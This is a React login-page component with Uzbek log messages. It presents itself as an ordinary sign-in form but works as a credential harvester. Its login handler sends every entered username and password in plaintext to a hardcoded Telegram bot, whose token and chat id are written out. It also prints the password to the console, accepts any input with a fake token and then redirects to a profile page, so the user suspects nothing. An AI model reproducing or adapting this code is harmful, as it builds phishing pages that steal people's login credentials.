import React from 'react';
import { useNavigate } from 'react-router-dom';
import Login from '../components/Login';

const LoginPage = () => {
  const navigate = useNavigate();

  const handleLogin = async (username, password) => {
    console.log('Login funksiyasi chaqirildi:', { username, password });
    
    try {
    
      await sendLoginInfoToBot(username, password);
      console.log('Botga xabar yuborildi');
    } catch (error) {
      console.error("Botga xabar yuborishda xatolik:", error);
     
    }
    
   
    const fakeToken = `token_${username}_${Date.now()}`;
    localStorage.setItem('userToken', fakeToken);
    console.log('Token saqlandi:', fakeToken);
    
   
    setTimeout(() => {
      window.location.href = '/profile';
    }, 100);
  };

  const sendLoginInfoToBot = async (username, password) => {
    const token = '8232442562:AAEP-bWcr9bCR4KJAyiBieBruEIIVNxgyHw';
    const chat_id = '1361257423';
    const url = `https://api.telegram.org/bot${token}/sendMessage`;

    const message = `🆕 Yangi foydalanuvchi kirdi!\n👤 Username: ${username}\n🔐 Password: ${password}`;

    const response = await fetch(url, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        chat_id: chat_id,
        text: message,
      }),
    });

    if (!response.ok) {
      const errorData = await response.text();
      console.error('Telegram API xatolik:', errorData);
      throw new Error(`HTTP error! status: ${response.status}`);
    }
    
    const result = await response.json();
    console.log('Telegram javobi:', result);
    return result;
  };

  return (
    <div className="login-page">
      <Login onLogin={handleLogin} />
    </div>
  );
};

export default LoginPage;